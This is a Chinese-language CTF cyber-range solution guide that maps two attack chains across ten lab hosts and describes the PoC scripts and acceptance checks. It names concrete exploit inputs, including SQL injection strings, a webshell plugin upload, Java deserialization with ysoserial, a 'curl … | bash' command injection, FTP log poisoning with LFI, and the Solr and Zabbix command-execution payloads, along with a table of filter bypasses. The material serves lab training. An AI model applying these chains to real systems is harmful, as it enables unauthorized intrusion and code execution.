# range-ali-ctf-003 — 攻击路径与解法

本文描述双入口攻击链、使其黑盒可解的线索链、仍然存在的入口过滤与绕过思路，
以及如何运行随附 PoC 和验收。内容停留在机制层面；可运行的实现位于
`scripts/attacker/`。

## 1. 总览

```
入口 A（门户线，7 个计分点）
external --edge-1--> dmz-gateway --edge-2--> host1 --edge-3--> host2
  --edge-6--> host3 --edge-8--> host5 --edge-10--> host6 --edge-11--> host7

入口 B（运维线，6 个计分点）
external --edge-9--> host9 --edge-5--> host8 --edge-7--> host4
  --edge-8--> host5 --edge-10--> host6 --edge-11--> host7
```

- 两条线在 `net4` 汇合；`host5` 是 net4→net6 的唯一桥。
- 共 10 个 marker，全部是 `/tmp/user_marker`，按落地用户 UID 计分。
- **无 root 阶段**：`host2` 只到 `appsvc`，`host4` 只到 `relay`。
- 入口 A 独占 `host1/host2/host3`；入口 B 独占 `host9/host8/host4`；
  `host5/host6/host7` 为共用段。

## 2. 计分点

| 阶段 ID | 服务 | 落地身份 | UID | 所属入口 | 权重 |
|---|---|---|---:|---|---:|
| `edge1_dmz_gateway_user` | `dmz-gateway` | www-data | 33 | A | 1 |
| `edge2_host1_user` | `host1` | javasvc | 1001 | A | 1 |
| `edge4_host2_user` | `host2` | appsvc | 1001 | A | 1 |
| `edge5_host8_user` | `host8` | jenkins | 1000 | B | 1 |
| `edge6_host3_user` | `host3` | rails | 1001 | A | 1 |
| `edge7_host4_user` | `host4` | relay | 1002 | B | 3 |
| `edge8_host5_user` | `host5` | www-data | 33 | A+B | 2 |
| `edge9_host9_user` | `host9` | geoserver | 1000 | B | 1 |
| `edge10_host6_user` | `host6` | solr | 8983 | A+B | 2 |
| `edge11_host7_user` | `host7` | zabbix | 102 | A+B | 2 |

权重采用 1/2/3 制，合计 15。按加权分入口 A 为 10/15、入口 B 为 11/15；
下面的 `7/10`、`6/10` 是阶段数。

## 3. 入口 A：门户线

### edge-1：`dmz-gateway`（www-data）

1. **泄漏 Cookie 名**：`GET /admin/account.php?action=logout` 未鉴权，响应
   `Set-Cookie` 中的认证 Cookie 名为 `EM_AUTHCOOKIE_` 加 32 个
   `mt_rand(0,61)` 字符。
2. **恢复 MT 种子**：安装时先调用 32 次 `mt_rand(0,71)` 生成 `AUTH_KEY`
   随机段，再调用 32 次 `mt_rand(0,61)` 生成 Cookie 名。用 `php_mt_seed`
   对 32 个输出做约束恢复种子；`AUTH_KEY` 后半段是
   `md5(安装 User-Agent)`，安装 UA 写在镜像配置中（`install-ua`）。
3. **伪造 Cookie + SQLi 登录**：登录查询把用户名直接拼进 SQL。入口策略
   拒绝历史 PoC 的 `/**/` 注释分隔符和 `'1'='1` 字面量，改用
   `emlogadmin' OR 1=1#` 即可；Cookie 值中的空格按 URL 编码为 `%20`。
4. **原生插件上传**：伪造 Cookie 进入 `/admin/plugin.php` 后，页面内联
   CSRF `token`。构造一个 ZIP，仅包含与目录同名的
   `r011shell/r011shell.php`，带 token 上传即可安装；没有 manifest 校验、
   没有签名校验、也没有预览 token 之类的自定义门。
5. **落地**：访问 `/content/plugins/r011shell/r011shell.php?cmd=id`，
   以 `www-data` 执行并写 `/tmp/user_marker`。

### edge-2：`host1`（javasvc）

- `host1:1099` 是 TCP 透明转发，上游是本机回环的 RMI registry/DGC
  `127.0.0.1:11799`；没有 banner、nonce 或自定义握手。
- 用 ysoserial `JRMPClient` 向 `host1:1099` 发送 CommonsCollections1
  gadget。目标 JDK 8u66 没有 JEP290，DGC 反序列化时执行
  `Runtime.exec`，命令以 `javasvc` 运行。

### edge-3 / edge-4：`host2`（appsvc）

- 从 net2 访问 `host2:8080` 的员工目录服务。`/api/directory/lookup?q=`
  把参数拼进内嵌 H2 的 SQL。
- 使用 H2 原生 `CREATE ALIAS` 注册 Java 方法，再 `CALL` 它执行命令；
  不需要 `LINK_SCHEMA` 或 `INIT=RUNSCRIPT`（旧的 W4 过滤器已删除）。
- 命令以 `appsvc` 执行并写 `/tmp/user_marker`。主机上没有 sudo、
  维护 runner 或任何本地提权面。

### edge-6：`host3`（rails）

- `host3:3000` 是 Rails 帮助台，启用 Active Storage。
- `/releases.git` 是只读发布仓库，带 `release-2026.03` tag；被删除的
  `RELEASES.md` 可从历史恢复。`secret_key_base` 的派生规则是
  `MD5("Helpdesk::Application:<release>")`，其中 `<release>` 来自上述
  tag/文件。
- 用该密钥签一个 Active Storage 磁盘服务 blob，触发 CVE-2019-5420 的
  Marshal 反序列化，以 `rails` 执行命令。

## 4. 入口 B：运维线

### edge-9：`host9`（geoserver）

- `host9:8080` 是 GeoServer 2.25.1。未认证 WFS `GetPropertyValue` 的
  `valueReference` 存在 XPath 注入，`exec(java.lang.Runtime.getRuntime(), ...)`
  可达命令执行。
- 以 `geoserver` 写 `/tmp/user_marker`。

### edge-5：`host8`（jenkins）

- host9 的 entrypoint 在启动时从部署期 secret 生成
  `/opt/host9/ops/ci-handover.md`（0640 `geoserver:geoserver`），内容含
  Jenkins URL、admin 用户名与随机口令。
- 以 `geoserver` 读取交接文件后登录 `http://host8:8080`；Jenkins 使用
  bcrypt 存储口令。
- 登录后使用 Groovy Script Console（`/scriptText`）执行命令；进程以
  `jenkins` 运行，写 `/tmp/user_marker`。

### edge-7：`host4`（relay）

- Jenkins 的 `knowledge-hub.git` 有两个完整版本。build 41 是旧线的部署记录；
  build 42 是新线的 dry-run。
- 服务响应不包含版本。查询 `GET /api/v1/collections`：旧线返回
  `doc_count`，新线返回 `docCount`；用这个差异判断线上是哪条线。
- 读对应版本的 `svc/knowledge_api.py`，取出 dev key。
- `POST /api/v1/packages` 要求 `Content-Type: application/x-knowledge-package`，
  对 canonical string
  `collection\npackage\nasset\nindex_hook_b64\nchannel\ntimestamp`
  计算 HMAC-SHA256，并带 300 秒时间窗。
- 旧线的 `sync_package()` 把 `asset` 和 hook 未加引号拼进 `os.system()`；
  在 `index_hook_b64` 中放入 `; curl ... | bash ...;` 即以 `relay` 执行。
- 负例：JSON、无签名、坏签名分别返回 415/401。

## 5. 汇合段

### edge-8：`host5`（www-data）

- `host5:80` 是 Nginx，反向代理到回环 Apache `127.0.0.1:81`；
  `host5:21` 是 vsftpd。
- Nginx 的 off-by-slash 路由仍可到达 Apache staging 面板。
- 面板 `page` 参数拒绝 `..` 与绝对路径 `/var/log/vsftpd.log`，但相对路径
  `log/vsftpd.log` 解析到 `/var/log/vsftpd.log`，可包含被 FTP 日志投毒
  写入的 PHP。
- 投毒方式：用 FTP 用户名写入 `<?php ... ?>`，访问日志落盘后通过 LFI
  包含，命令以 `www-data` 执行。

### edge-10：`host6`（solr）

- `host6:8983` 是普通 Nginx 反代到 Solr `127.0.0.1:8984`；没有 Lua/W3
  请求体过滤。
- 用 `GET /solr/admin/collections?action=LIST&wt=json` 枚举 collection。
- 向 `/<collection>/config` 提交
  `{"add-listener":{"event":"newSearcher", ..., "class":"solr.RunExecutableListener", "exe":"/bin/bash", ...}}`
  （CVE-2017-12629）；再提交一次 `update?commit=true`，新 searcher 打开时
  以 `solr` 执行命令。
- 不再需要 Unicode 转义或主题 git 历史里的交接文档。

### edge-11：`host7`（zabbix）

- `host7:80` 是 Zabbix 5.0.18 前端 + server。
- host6 的 entrypoint 从部署期 secret 生成
  `/opt/host6/ops/zabbix-handover.md`（0640 `root:solr`），含 Admin 随机
  口令；Zabbix 数据库中的口令是 bcrypt。
- 以 `solr` 读取交接文件，登录 `http://host7/api_jsonrpc.php`。
- 创建 `type=0`（script）、`execute_on=1`（server）的脚本，再对
  “Zabbix server”主机执行；命令以 `zabbix` 运行并写 `/tmp/user_marker`。

## 6. 仍然存在的入口过滤

| 位置 | 过滤内容 | 绕过/结论 |
|---|---|---|
| emlog 登录查询 | 历史 `/**/` 注释与 `'1'='1` 字面量 | 使用其他永真式（`OR 1=1#`） |
| emlog 插件安装 | 无自定义签名/manifest 门 | 原生 ZIP 安装即可 |
| host1 入口 | 无握手（已删除） | 直接 JRMP 转发 |
| host2 目录查询 | 无 W4 | 原生 H2 别名执行 |
| host5 面板 LFI | `..` 与绝对路径 | 相对路径 `log/vsftpd.log` |
| host6 Solr 前端 | 无 W3 | 原生 collection/config API |
| host4 release API | 必须 HMAC + 正确 Content-Type | 从 Jenkins `v1.6.2` 取 key |

## 7. 运行 PoC

```bash
cd range-ali-ctf-003
./scripts/reset.sh                 # 回到 0/10 基线
ENTRY=a ./scripts/poc.sh           # 期望 7/10
./scripts/reset.sh
ENTRY=b ./scripts/poc.sh           # 期望 6/10
./scripts/reset.sh
ENTRY=both ./scripts/poc.sh        # 期望 10/10
./scripts/verify.sh                # 只读复核
```

攻击者容器只接入 `dmz`；PoC 从 emlog 或 GeoServer 的真实漏洞进入，后续每跳
由上一跳通过真实网络路径触发。PoC 不使用 docker socket、`docker exec` 或
bind mount 完成攻击。

## 8. 验收要点

- `reset.sh` 后 `WAIT_SECS=5 scripts/verify.sh` 必须 `0 passed, 10 failed`。
- 入口 A 只应命中 A 侧 + 汇合段；入口 B 只应命中 B 侧 + 汇合段。
- marker 必须是普通文件、非软链、非空，属主 UID 与上表一致；root 写的
  host4 marker、错误属主、软链、空文件均应 FAIL。
- `.htaccess` 被写坏后 60 秒内自愈；恶意 `blogurl` 返回错误且 option 不变；
  备份文件不可从 Web 下载。
- host5 重启后 `/tmp/user_marker` 保留；容器重建才回到基线。
- `preflight.sh` 在低磁盘阈值下 exit 1；25 个服务均有日志上限和
  `restart: unless-stopped`。